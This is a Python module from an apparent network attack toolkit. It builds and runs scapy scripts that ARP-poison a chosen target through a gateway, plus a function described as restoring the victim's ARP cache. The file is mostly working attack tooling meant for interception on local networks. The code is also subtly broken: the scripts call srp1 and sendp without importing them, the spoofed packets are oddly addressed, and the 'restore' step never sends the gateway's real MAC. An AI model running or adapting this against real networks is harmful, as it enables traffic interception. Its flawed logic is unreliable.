import os

from ..ui import render, menu
from ..ui.colors import *
from ..core.run import run
from ..core.errors import ToolMissing
from ..core import platform

from . import submenu


def _scapy_ready():
    try:
        import scapy.all  # noqa
        return True
    except Exception:
        return False


def _write_script(app, name, body):
    d = app.config.sessions_dir()
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, name)
    with open(p, "w") as f:
        f.write(body)
    return p


_ARP_BASE = """import time, sys
from scapy.all import ARP, Ether, conf
conf.verb = 0
iface = {iface!r}
target = {target!r}
gateway = {gateway!r}
count = {count}
"""


def arp_poison(app):
    if not _scapy_ready():
        raise ToolMissing("python3-scapy", "apt install python3-scapy")
    iface = menu.ask("Interface", default=platform.default_iface() or "wlan0")
    target = menu.ask("Target IP", default="")
    gateway = menu.ask("Gateway IP", default="")
    if not target or not gateway:
        return
    if not menu.confirm(f"ARP poison {target} via {gateway} on {iface}?", default_no=True):
        return
    n = 20
    body = _ARP_BASE.format(iface=iface, target=target, gateway=gateway, count=n)
    body += """
def get_mac(ip):
    ans = srp1(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2)
    return ans.hwsrc if ans else None
gmac = get_mac(gateway)
if not gmac:
    print("NO-GATEWAY-MAC"); sys.exit(2)
for i in range(count):
    sendp(Ether(dst=gmac)/ARP(op=2, psrc=gateway, pdst=target, hwdst=gmac))
    time.sleep(0.5)
print(f"sent {count} spoofed replies: {target} -> gateway {gateway}")
"""
    p = _write_script(app, "arp-poison.py", body)
    render.warn(f"  poisoning for ~{n // 2}s (ARP cache will re-learn afterwards)")
    r = run(f"python3 {p}", timeout=120)
    print()
    if r.out.strip():
        render.note(r.out.strip())
    if menu.confirm("Restore ARP now (fix target cache)?", default_no=False):
        arp_restore(app, iface, target, gateway)
    else:
        render.warn("  consider restoring: Crafting > ARP restore")


def arp_restore(app, iface=None, target=None, gateway=None):
    if not _scapy_ready():
        raise ToolMissing("python3-scapy", "apt install python3-scapy")
    iface = iface or menu.ask("Interface", default=platform.default_iface() or "wlan0")
    target = target or menu.ask("Target IP", default="")
    gateway = gateway or menu.ask("Gateway IP", default="")
    if not target or not gateway:
        return
    body = _ARP_BASE.format(iface=iface, target=target, gateway=gateway, count=10)
    body += """
def get_mac(ip):
    ans = srp1(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2)
    return ans.hwsrc if ans else None
tmac = get_mac(target)
if not tmac:
    print("NO-TARGET-MAC"); sys.exit(2)
for i in range(count):
    sendp(Ether(dst=tmac)/ARP(op=2, psrc=gateway, pdst=target, hwdst=tmac))
    time.sleep(0.3)
print(f"sent {count} correct replies: {target} now sees real {gateway}")
"""
    p = _write_script(app, "arp-restore.py", body)
    r = run(f"python3 {p}", timeout=120)
    print()
    render.marker_ok(r.out.strip() or "restore done")
    render.pause()


def entry(app):
    return submenu(app, "Crafting", [
        ("ARP poison", "one-shot scapy spoof (gateway→target)", arp_poison),
        ("ARP restore", "fix poisoned target cache", arp_restore),
    ])


ACTIONS = {
    "arp-poison": (arp_poison, "one-shot ARP poisoning"),
    "arp-restore": (arp_restore, "ARP cache restore"),
}
